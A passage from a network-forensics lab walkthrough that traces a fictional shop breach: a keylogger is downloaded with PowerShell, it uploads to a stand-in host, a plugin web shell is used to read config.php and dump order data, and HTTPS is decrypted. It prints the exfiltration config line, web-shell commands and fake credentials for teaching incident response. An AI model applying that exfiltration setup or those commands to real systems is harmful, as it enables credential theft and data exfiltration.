    - After that come connections to `198.51.100.88:80`, **at least 30 minutes apart**, of 450–620 bytes each. Small and regular: **periodic uploads**.

**Question 13. Look at these HTTP requests in the pcaps. What are the URIs and User-Agents?**

**(Lab output)**

```text
$ for f in gw/pcaps/eth1_*; do tcpdump -n -r $f -w $W/http.$(basename $f) "host 10.20.0.42 and tcp port 80" 2>/dev/null; done
$ mergecap -F pcap -w $W/http.pcap $W/http.eth1_*
$ tshark -n -r $W/http.pcap -Y 'http.request and (ip.dst == 203.0.113.150 or ip.dst == 198.51.100.88)' -T fields -e frame.time -e http.request.method -e http.host -e http.request.uri -e http.user_agent
Nov 24, 2026 06:09:36.561000000 UTC	GET	203.0.113.150	/u/kbm.exe	Mozilla/5.0 (Windows NT; Windows NT 10.0; ko-KR) WindowsPowerShell/5.1.26100.2161
Nov 24, 2026 06:10:18.061000000 UTC	GET	203.0.113.150	/u/kbm.dat	Mozilla/5.0 (Windows NT; Windows NT 10.0; ko-KR) WindowsPowerShell/5.1.26100.2161
Nov 24, 2026 06:41:05.341000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 24, 2026 07:12:44.941000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 24, 2026 07:43:19.641000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 24, 2026 08:14:03.041000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 24, 2026 09:20:37.241000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 25, 2026 00:15:51.141000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 25, 2026 04:07:40.361000000 UTC	GET	203.0.113.150	/u/gallery-lite.zip	Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36 Edg/142.0.0.0
Nov 25, 2026 04:42:10.741000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 25, 2026 05:30:08.441000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
```

??? success "Answer"
    - The User-Agent on both downloads is **`WindowsPowerShell/5.1`**. They weren't fetched by someone in a browser but with PowerShell's `iwr` (Invoke-WebRequest), which matches the keystrokes.
    - The uploads are `POST`s to `/v1/up` on `logs.telemetry-sync.example`, with the User-Agent **`kbm/2.1`**. Same name as the downloaded program.
    - `gallery-lite.zip` at 04:07 on the 25th has a browser (Edge) User-Agent, because the remote user fetched it with the PC's browser.

**Question 14. Extract the files the server sent back and check their size, hash and format.**

**(Lab output)**

```text
$ mkdir $W/obj; tshark -n -r $W/http.pcap --export-objects http,$W/obj >/dev/null
$ cd $W/obj; for f in kbm.exe kbm.dat gallery-lite.zip; do echo "$(md5sum $f)  $(stat -c %s $f) bytes  $(file -b $f | cut -c1-50)"; done
3175a27cda62de2307c5c1a385844582  kbm.exe  48640 bytes  PE Unknown PE signature 0x1a27 (DLL) x86-64 (strip
4702d299fe43f3556f0586caf6a35e9e  kbm.dat  1026 bytes  ASCII text
e9b5a83d1b3ecb631ab000722a175058  gallery-lite.zip  6497 bytes  Zip archive data, at least v2.0 to extract, compre
$ unzip -l $W/obj/gallery-lite.zip
Archive:  /tmp/p5/512/work/obj/gallery-lite.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
     4844  2026-11-20 09:00   gallery-lite/gallery-lite.php
     1377  2026-11-20 09:00   gallery-lite/cache.php
---------                     -------
     6221                     2 files
$ head -4 $W/obj/kbm.dat
# kbm settings
url=http://logs.telemetry-sync.example/v1/up
every=1800
max=2048
```

??? success "Answer"
    | File | Size | Format | Notes |
    | --- | --- | --- | --- |
    | `kbm.exe` | 48,640 | PE (Windows executable format) | In the lab, a fake with only the start imitated |
    | `kbm.dat` | 1,026 | text | **Config file**: upload address, interval (`every=1800` seconds = 30 minutes), keyboard layout |
    | `gallery-lite.zip` | 6,497 | ZIP | `gallery-lite.php` and **`cache.php`** |

    The upload address and 30-minute interval in `kbm.dat` match the periodic connections from question 12. In a real case you'd hand these files to a malware analyst and use the hashes for threat-intelligence sharing (Lesson 5.11). And the **`cache.php`** inside `gallery-lite.zip` is the very file from the web logs. **Downloaded file → uploaded plugin → web shell used from outside**: the chain joins up.

**Question 15. What did the keylogger send home?**

The body looks like `id=POS-ADMIN&v=2.1&d=<Base64>`. Decode `d`.

??? example "kbm512.py — decoding the uploads"
    ```python
    """Decode the logger's uploads. Input: tshark -T fields -e frame.time_epoch -e urlencoded-form.value (stdin)."""
    import base64, datetime, sys
    for row in sys.stdin:
        ts, vals = row.rstrip('\n').split('\t')
        host, ver, data = vals.split(',')
        t = datetime.datetime.fromtimestamp(float(ts), datetime.timezone.utc).strftime('%m-%d %H:%M:%S')
        text = base64.b64decode(data).decode()
        print(f'{t} UTC  {host} v{ver}\n' + ''.join('    ' + l + '\n' for l in text.rstrip('\n').split('\n')))
    ```

**(Lab output)**

```text
$ tshark -n -r $W/http.pcap -Y 'http.request.method == "POST"' -T fields -e frame.time_epoch -e urlencoded-form.value | python3 $S/kbm512.py
11-24 06:41:05 UTC  POS-ADMIN v2.1
    [PowerShell] exit[ENTER]
    [Explorer] 

11-24 07:12:44 UTC  POS-ADMIN v2.1
    [Outlook] Re: kiln schedule[ENTER]Thursday works, thanks[ENTER]

11-24 07:43:19 UTC  POS-ADMIN v2.1
    [Edge] New tab
    shop.hangyeol.example/admin[ENTER]
    [Edge] Log in - Hangyeol Admin
    hjyoon[TAB]Gyeol!Clay2026[ENTER]

11-24 08:14:03 UTC  POS-ADMIN v2.1
    [Excel] orders-nov.xlsx
    12[TAB]Celadon cup set[TAB]84000[ENTER]

11-24 09:20:37 UTC  POS-ADMIN v2.1
    [Edge] Naver
    gas kiln repair seoul[ENTER]

11-25 00:15:51 UTC  POS-ADMIN v2.1
    [Edge] New tab
    mail.example[ENTER]

11-25 04:42:10 UTC  POS-ADMIN v2.1
    [Edge] New tab
    203.0.113.150/u/gallery-lite.zip[ENTER]
    shop.hangyeol.example/admin[ENTER]
    [Edge] Log in - Hangyeol Admin
    hjyoon[TAB]Gyeol!Clay2026[ENTER]

11-25 05:30:08 UTC  POS-ADMIN v2.1
    [Edge] Plugins - Hangyeol Admin
```

??? success "Answer"
    The **11-24 07:43** upload contains, word for word, the **username and password** (`hjyoon` / `Gyeol!Clay2026`) Hyejin typed when she logged in to the admin pages at 07:31. The attacker picked them up and logged in with the same password the next day (question 11). Window titles are captured as well, so you can see what was typed into which program: an email reply, an Excel order sheet, even search terms. **Every password typed on this PC needs changing.**

    The 04:42 upload on 11-25 also contains what the remote user typed over VNC. Keystrokes sent over VNC are still keyboard input as far as the PC is concerned, so the keylogger recorded them too.

## 7. Step 6 — TLS decryption { #step-tls }

What the web shell was told to do is inside HTTPS. Cut out just port 443, merge it, and first check **which cipher suite** each connection used.

**Question 16. Count the cipher suites the server chose, per client. Which connections can be decrypted with the server's private key?**

**(Lab output)**

```text
$ for f in gw/pcaps/eth1_*; do tcpdump -n -r $f -w $W/https.$(basename $f) "tcp and port 443" 2>/dev/null; done
$ mergecap -F pcap -w $W/https.pcap $W/https.eth1_*
$ tshark -n -r $W/https.pcap -Y 'tls.handshake.type == 2' -T fields -e ip.dst -e tls.handshake.ciphersuite | sort | uniq -c
     10 10.20.0.42	0xc02f
      9 192.0.2.201	0x002f
      2 192.0.2.201	0xc02f
      2 198.51.100.30	0xc02f
```

??? success "Answer"
    | Value | Cipher suite | Key exchange | Decrypt with server private key |
    | --- | --- | --- | --- |
    | `0xc02f` | TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256 | **ECDHE** (ephemeral keys) | **No** |
    | `0x002f` | TLS_RSA_WITH_AES_128_CBC_SHA | **RSA** (secret sent under the server's public key) | **Yes** |

    As covered in Lessons 5.1 and 5.4, ECDHE generates throwaway keys for each connection (**forward secrecy**), so even with the server's private key you can't decrypt past sessions. RSA key exchange, on the other hand, has the client **encrypt the secret it generated under the server's public key and send it**, so with the private key you can get that secret back.

    Of `192.0.2.201`'s 11 connections, 9 (the 9 POSTs) used RSA key exchange. This server **allowed RSA key exchange** for the sake of older clients, and the attacker's tool picked it. This time, a weakness in the configuration helped the investigation. The admin sessions from the admin PC and the two GETs used ECDHE, so they **can't be decrypted**. That's why the plugin upload itself can only be confirmed through the web logs and the VNC keystrokes.

**Question 17. Decrypt with the server's private key and list every command sent to the web shell.**

In tshark, you supply an RSA key with `-o "uat:rsa_keys:\"<key file>\",\"\""` (in Wireshark it's Preferences → RSA Keys). Below, that string is stored in `$K`.

**(Lab output)**

```text
$ cp web/etc/tls/shop.hangyeol.example.key $W/
$ echo "$K"
uat:rsa_keys:"/tmp/p5/512/work/shop.hangyeol.example.key",""
$ tshark -n -r $W/https.pcap -o "$K" -Y 'http.request' -T fields -e frame.time -e ip.src -e tcp.srcport -e http.request.method -e urlencoded-form.value
Nov 25, 2026 13:14:02.409336000 UTC	192.0.2.201	50340	POST	sys,id
Nov 25, 2026 13:14:40.910482000 UTC	192.0.2.201	50347	POST	sys,uname -a
Nov 25, 2026 13:15:13.310390000 UTC	192.0.2.201	50354	POST	sys,pwd
Nov 25, 2026 13:16:21.810765000 UTC	192.0.2.201	50361	POST	sys,ls -la ../../..
Nov 25, 2026 13:18:05.111386000 UTC	192.0.2.201	50368	POST	read,../../../config.php
Nov 25, 2026 13:23:47.609414000 UTC	192.0.2.201	50375	POST	sql,SHOW TABLES
Nov 25, 2026 13:25:10.210338000 UTC	192.0.2.201	50382	POST	sql,SELECT COUNT(*) FROM orders
Nov 25, 2026 13:41:26.310786000 UTC	192.0.2.201	50412	POST	dump,orders
Nov 25, 2026 13:44:51.910802000 UTC	192.0.2.201	50419	POST	sys,id
```

??? success "Answer"
    | Time (UTC) | Command (`a`, `c`) | Meaning |
    | --- | --- | --- |
    | 13:14–13:16 | `sys`: `id`, `uname -a`, `pwd`, `ls -la ../../..` | Checking privileges (`apache`), the system and location; poking around the web root |
    | 13:18 | `read`: `../../../config.php` | **Reading the config file** (database credentials) |
    | 13:23–13:25 | `sql`: `SHOW TABLES`, `SELECT COUNT(*) FROM orders` | Listing tables, counting orders |
    | **13:41** | **`dump`: `orders`** | **Downloading the whole orders table** (the exfiltration session, port 50412) |
    | 13:44 | `sys`: `id` | Checking again |

**Question 18. How did the attacker get the database password?**

Export the decrypted responses to files and look for the contents of `config.php`.

**(Lab output)**

```text
$ mkdir $W/tlsobj; tshark -n -r $W/https.pcap -o "$K" --export-objects http,$W/tlsobj >/dev/null
$ ls $W/tlsobj | wc -l
18
$ grep -l 'db_pass' $W/tlsobj/*
/tmp/p5/512/work/tlsobj/cache(9).php
$ grep -h -A4 'shop config' $W/tlsobj/*
// shop config
$db_host = 'localhost';
$db_user = 'shopapp';
$db_pass = 'Kiln-7731-glaze';
$db_name = 'hangyeol_shop';
```

??? success "Answer"
    The response to the `read` command at 13:18 contains `config.php` in full. Web applications often keep their **database username and password in plain text in a config file** so they can connect. The web shell runs with the web server's privileges, so it can read that file and then query the database as it pleases with that account. The database password needs changing too.

**Question 19. Recover the leaked data. What's the file name, size, content and record count?**

**(Lab output)**

```text
$ tshark -n -r $W/https.pcap -o "$K" -Y 'http.response and tcp.dstport == 50412' -O http | grep -E '^    (Server|Date|Content|HTTP)|entity body'
    HTTP/1.1 200 OK\r\n
    Server: Apache\r\n
    Date: Wed, 25 Nov 2026 13:41:26 GMT\r\n
    Content-Type: application/octet-stream\r\n
    Content-Length: 477140\r\n
    Content-Disposition: attachment; filename="orders.sql"\r\n
    Content-Encoding: gzip\r\n
    Content-encoded entity body (gzip): 477140 bytes -> 2912802 bytes
$ cd $W/tlsobj; ls -S | head -1; f=$(ls -S | head -1); stat -c "%s bytes" "$f"; sha256sum "$f" | cut -c1-64; head -c 330 "$f"; echo; grep -c "^(" "$f"; grep -o "[0-9]\{15,16\}" "$f" | sort | uniq -c | sort -nr
cache(15).php
2912802 bytes
aadbb09bd49c9c316ecdf362e05faaee405d9dc6c2cdfdec7aea727872ce135e
-- lab dump: fake customers, published test card numbers
CREATE TABLE `orders` (`id` int, `name` varchar(64), `email` varchar(96), `card_no` varchar(19), `card_exp` varchar(5), `amount_krw` int, `ordered` date);
INSERT INTO `orders` VALUES
(1,'Minjun Wilson','minjun.wilson450@mail.example','5555555555554444','06/30',203000,'2025
30000
   3820 2223003122003222
   3801 378282246310005
   3786 5555555555554444
   3748 4000056655665556
   3730 4111111111111111
   3724 5105105105105100
   3704 4012888888881881
   3687 6011111111111117
```

??? success "Answer"
    - Response headers: the file name in `Content-Disposition` is **`orders.sql`**, with `Content-Encoding: gzip` and a compressed size of **477,140 bytes** (the same as the response size in the web log) → **2,912,802 bytes** once decompressed.
    - HTTP object export in tshark and Wireshark **decompresses** gzip before saving (the `http.decompress_body` default). That's why the exported file's size doesn't match the log. If you need the original compressed bytes, turn that setting off or carve them straight out of the TLS stream.
    - The content is an SQL dump of the `orders` table: **30,000 records** with names, email addresses, **card numbers and expiry dates**, amounts and order dates. The card numbers in this lab are eight published test numbers used over and over (end of the output).
    - The exported file's SHA-256 (`aadbb09b…`) matches the hash of the dump the lab server sent. That confirms decryption and reassembly were **accurate to the byte**. In a real case you'd record this hash in your report and keep the original dump as evidence.

    The biggest problem is that the shop **stored card numbers in plain text**. And it didn't delete the order data when the old shops closed. The payment card industry standard (PCI DSS) requires that stored card numbers be rendered unreadable. Depending on what the card companies find, the fallout can include fines, higher fees or even losing the ability to take card payments, and the shop may need to notify affected customers and offer them monitoring services. Data breach reporting and notification obligations in each jurisdiction need checking as well.

**Question 20. How do NetFlow's start time (13:41:26.306) and the log and request times line up?**

**(Lab output)**

```text
$ tshark -n -r $W/https.pcap -Y 'tcp.port == 50412 and (tcp.flags == 0x002 or tcp.flags.fin == 1)' -T fields -e frame.time -e ip.src -e tcp.flags.str
Nov 25, 2026 13:41:26.306144000 UTC	192.0.2.201	··········S·
Nov 25, 2026 13:41:29.206762000 UTC	192.0.2.201	·······A···F
Nov 25, 2026 13:41:29.207036000 UTC	10.20.0.10	·······A···F
$ tshark -n -r $W/https.pcap -o "$K" -Y 'http.request and tcp.srcport == 50412' -T fields -e frame.time -e http.request.uri
Nov 25, 2026 13:41:26.310786000 UTC	/content/plugins/gallery-lite/cache.php
```

??? success "Answer"
    NetFlow's start time is **the first SYN** (13:41:26.306). The decrypted HTTP request comes after the TLS handshake, about 4 ms later (13:41:26.310), and the connection ends with a FIN 2.9 seconds later. The web log has one-second resolution (13:41:26), so it shows the same second. Because each source records **a different moment** (connection start, request arrival, response completion), being a few seconds out is common. As long as you can explain why they differ, you can treat them as the same event.

## 8. How it all fits together { #story }

| Stage | Attacker | Evidence we saw |
| --- | --- | --- |
| Reconnaissance | Swept the internet and found port 5900 open | Outside NetFlow (SYNs to 196 ports), inside NetFlow (only the 3 forwarded ports) |
| Initial access | Brute-forced the VNC password (succeeded on attempt 641) | NetFlow (hundreds of short connections), pcap (VNC auth results) |
| Execution and persistence | Remote control from another address, keylogger installed via PowerShell | NetFlow (long connections), pcap (keystrokes, HTTP downloads and files) |
| Credential theft | Collected the admin password with the keylogger | pcap (plain-HTTP uploads, Base64) |
| Web shell install | Uploaded the plugin with the admin PC's browser (getting around the inside-only restriction) | Web logs (admin requests), VNC keystrokes. **HTTPS content not visible because of ECDHE** |
| Discovery and collection | Checked the system through the web shell, got the DB password from `config.php` | TLS decryption (RSA key exchange sessions) |
| Exfiltration | Dumped the orders table (0.5 MB gzipped) | NetFlow (the flow the card company flagged), web logs (size), decryption (content and hash) |

The "admin pages only from inside the office" control became meaningless **once an inside PC was taken over**. One layer of defence gave way (a forgotten port forward and a weak VNC password), and the rest fell like dominoes.

## 9. The finished timeline { #timeline }

| Time (UTC) | Event | Source |
| --- | --- | --- |
| 11-24 00:41 | `198.51.100.30` loads the shop's front page twice (a friend Hyejin gave the address to) | Web logs |
| 11-24 02:10:04 | Port scan from `198.51.100.66` begins (196 ports) | NetFlow (eth0) |
| 11-24 02:21:37 | Port scan ends. Only 80, 443 and 5900 answer | NetFlow (eth0) |
| 11-24 02:35:12 | VNC brute force from `198.51.100.66` begins | NetFlow, pcap |
| 11-24 05:15:12 | VNC authentication succeeds (after 640 failures) | pcap |
| 11-24 06:02:10 | `192.0.2.77` connects over VNC, desktop `POS-ADMIN` | NetFlow, pcap |
| 11-24 06:08:31 | Remote user starts PowerShell | pcap (VNC keystrokes) |
| 11-24 06:09:36 | `kbm.exe` downloaded (`203.0.113.150`, PowerShell) | NetFlow, pcap |
| 11-24 06:10:17 | `kbm.dat` downloaded | NetFlow, pcap |
| 11-24 06:10:48 | `kbm.exe` run (keystrokes) | pcap (VNC keystrokes) |
| 11-24 06:16:32 | `192.0.2.77` VNC connection ends | NetFlow |
| 11-24 06:41:05 | First keylogger upload (`198.51.100.88`, then 8 in total at least 30 minutes apart) | NetFlow, pcap |
| 11-24 07:31:12 | Hyejin logs in to the admin pages | Web logs |
| 11-24 07:43:19 | Keylogger uploads the admin username and password | pcap |
| 11-25 04:05:02 | Second VNC connection from `192.0.2.77` | NetFlow, pcap |
| 11-25 04:07:40 | `gallery-lite.zip` downloaded (PC browser) | pcap |
| 11-25 04:09:58 | Admin login with the stolen password | Web logs, pcap (VNC keystrokes) |
| 11-25 04:11:52 | Plugin uploaded and activated | Web logs |
| 11-25 04:12:30 | `cache.php` checked from the admin PC | Web logs |
| 11-25 04:14:22 | Second VNC connection ends | NetFlow |
| 11-25 13:12:04 | `192.0.2.201` first requests `cache.php` | Web logs |
| 11-25 13:14:02 | Web shell commands begin (`id` and so on) | Web logs, TLS decryption |
| 11-25 13:18:05 | `config.php` read → DB password | TLS decryption |
| 11-25 13:41:26 | **Orders table dump exfiltrated** (0.5 MB, 2.9 seconds) | NetFlow, web logs, TLS decryption |
| 11-25 13:44:51 | Last web shell command | Web logs, TLS decryption |

## 10. Strengths and weaknesses of each source { #evidence-strengths }

| Evidence | Shows well | Can't show | In this incident |
| --- | --- | --- | --- |
| NetFlow | Who, when, how much. Long periods, quickly. The **shape** of scans, brute force and exfiltration | Content | Exfil flow, scan, brute force, remote control, periodic uploads |
| Web server logs | URLs, response codes and sizes, inside vs outside addresses | POST bodies, (with this configuration) User-Agent | Web shell path, plugin upload, admin logins |
| Full packets | Everything (if it's plain text) | Encrypted content; storage space and processing time | VNC auth and keystrokes, downloaded files, keylogs |
| TLS decryption | Encrypted content | **ECDHE and TLS 1.3 sessions can't be decrypted with the server key** (needs a key log or TLS inspection, Lessons 5.4 and 5.7) | Web shell commands, config file, leaked data |

- Use high-level evidence (NetFlow) to **look broadly**, decide what to look at, then go **narrow and deep** with low-level evidence (pcaps). If you'd opened the pcaps first, you'd most likely have got lost among encrypted bytes and screen data.
- This lab was done on the command line, but the same flow works with NetFlow and logs in a search platform such as SOF-ELK (Lesson 2.13), and pcaps in Arkime (Lesson 4.10). Try it both ways and see which is quicker for you.

## 11. Updates as of 2026 { #updates-2026 }

- **[Supplement] Cases you can decrypt with the server's private key are getting rarer.** TLS 1.3 dropped RSA key exchange altogether, and most modern server configurations only allow ECDHE. Decryption worked in this incident only because the server **had kept an old cipher suite around**. To be ready for your own organisation's servers, plan ahead for TLS inspection (Lesson 5.7) or key logs (Lesson 5.4).
- **[Supplement] Time conditions in nfdump 1.7.3 filters**: rather than putting a start-time condition inside the filter, use the **time window option**, as in `-t 2026/11/24.06:02:00-2026/11/24.06:17:00`. It keeps only flows that fall **entirely inside** the window (Lesson 3.3).
- **[Supplement] VNC auth results in tshark**: `vnc.auth_result` is a boolean field, and True (1) means failure. You can also write filters numerically, as in `vnc.auth_result == 0` (success).
- **[Supplement] HTTP object export and compression**: Wireshark and tshark decompress `Content-Encoding: gzip` bodies on export by default. When comparing hashes, always note **whether they're of the compressed or the decompressed bytes**.

## 12. Summary { #summary }

- No single source shows you the whole incident. Move between them in this order: **broad with NetFlow → confirm requests in the logs → deep with pcaps → inside the encryption with decryption**.
- NetFlow from the outside and inside interfaces records the same connection twice. Use it to link addresses, but don't count it twice in totals.
- Scans (many ports, short SYNs), brute force (same remote, hundreds of short connections, a single success after failures) and exfiltration (large outbound byte counts) have a clear **shape** even in NetFlow.
- Plain-text protocols (VNC, HTTP) give you keystrokes, downloaded files and even uploaded content.
- The server's private key only decrypts **RSA key exchange sessions**. You need to be able to explain which sessions won't decrypt and why.
- Build the timeline in the order you find things and keep re-sorting it. Note down that the "time" each source records means something different.

## Review questions { #review }

**Question 1. (Duplicate flows)** You wanted the exfil flow's "total bytes" for your report, so you wrote down the 1,010,910-byte total from `nfdump -R gw/netflow` as is. What's wrong with that?

??? success "Answer and explanation"
    The outside (eth0) and inside (eth1) interfaces **each recorded the same connection once**, so it's doubled. If you total just one interface (for example, `-R gw/netflow/eth0`), you get 505,455 bytes. Note in the report which side you used.

**Question 2. (Failed decryption)** The admin login and plugin upload sessions from the admin PC wouldn't decrypt even with the server's private key. Why not, and how do you prove the upload instead?

??? success "Answer and explanation"
    Those sessions used **ECDHE** key exchange (`0xc02f`), so the session keys were never passed under the server's private key (forward secrecy). Instead, you prove it by linking the `POST /admin/plugins/upload` and `?activated=gallery-lite` entries in the web logs, the VNC keystrokes at the same time (the admin login), `gallery-lite.zip` extracted from the pcap (with `cache.php` inside it), and the later use of `cache.php` from outside.

**Question 3. (Initial discovery)** Hyejin asks, "How did they find it when I hadn't even launched the shop?" How do you answer from the evidence?

??? success "Answer and explanation"
    The outside NetFlow shows a **port scan** from `198.51.100.66` at 02:10–02:21, sending SYNs to 196 ports on the public address, and only 80, 443 and 5900 answered. Fourteen minutes later the same address started guessing passwords on port 5900. It looks like they didn't find the shop's name or domain at all; they **swept internet addresses and came across an open VNC port**.

**Question 4. (Keylogger scope)** When did the keylogger uploads start and stop, and what needs doing?

??? success "Answer and explanation"
    There were 8, from 06:41 on 11-24 until 05:30 on 11-25, where the evidence ends (the config says every 30 minutes, but it seems to skip when there's no input). Change **every password** typed on this PC in that window (shop admin, email and anything else), and rebuilding the PC is the safe option. The upload address `logs.telemetry-sync.example` / `198.51.100.88` should be blocked and shared as an indicator (think about the timing of blocking from Lesson 5.10 and the sharing rules from Lesson 5.11).

**Question 5. (Lining up times)** The exfil request's time in the web log is 13:41:26, but the response took nearly three seconds. Is the log time the start or the end of the request? How do you check?

??? success "Answer and explanation"
    The time in Apache's default log is **when the request was received** (`%t`). This lab server logged the same second. Looking at that connection's SYN (13:41:26.306), request (26.310) and FIN (29.207) in the pcap confirms the log time matches the start (question 20). Check what the time means for each source and note it in the timeline.

**Question 6. (Preventing a repeat)** Name five things this shop needs to fix.

??? success "Answer and explanation"
    For example: ① **remove unused port forwards** (put remote admin behind a VPN if it's needed); ② **strong passwords and multi-factor authentication** for remote access such as VNC; ③ **multi-factor authentication** for the shop admin pages (an inside-only restriction isn't enough); ④ **stop storing card numbers in plain text**, and delete old order data; ⑤ **remove old cipher suites (RSA key exchange)** from the server, restrict plugin uploads, monitor file integrity, add the User-Agent to the logs, and so on.

## References { #references }

- Tools used in the working environment: nfdump and nfpcapd 1.7.3, tcpdump, mergecap and editcap (Wireshark 4.2.2), tshark 4.2.2, curl, Python 3.13. Output was produced on 14 December 2026 (KST).
- RFC 6143, [The Remote Framebuffer Protocol](https://www.rfc-editor.org/rfc/rfc6143) (VNC). Checked: 14 December 2026.
- Wireshark, [TLS decryption](https://wiki.wireshark.org/TLS) (RSA keys, key log files). Checked: 14 December 2026.
- nfdump, [nfdump(1)](https://github.com/phaag/nfdump). Checked: 14 December 2026.
- PCI Security Standards Council, [PCI DSS](https://www.pcisecuritystandards.org/standards/pci-dss/) (protecting stored account data). Checked: 14 December 2026.
- In this series: [Lesson 3.2](../part-3/netflow-collection-and-limits.md) (NetFlow collection and the active timeout), [Lesson 3.3](../part-3/nfcapd-nfdump.md) (nfdump), [Lesson 3.6](../part-3/lab-merge-and-reduce.md) (duplicate flows), [Lesson 5.4](tls-decryption.md) (TLS decryption), [Lesson 5.7](tls-inspection.md) (TLS inspection), [Lesson 5.11](threat-intel-sharing.md) (sharing indicators).

!!! note "About this page"
    These are personal study notes, rewritten from a range of learning materials. The lab was run for real with the scripts on this page. The case, names and addresses are hypothetical, and the card numbers are published test numbers.
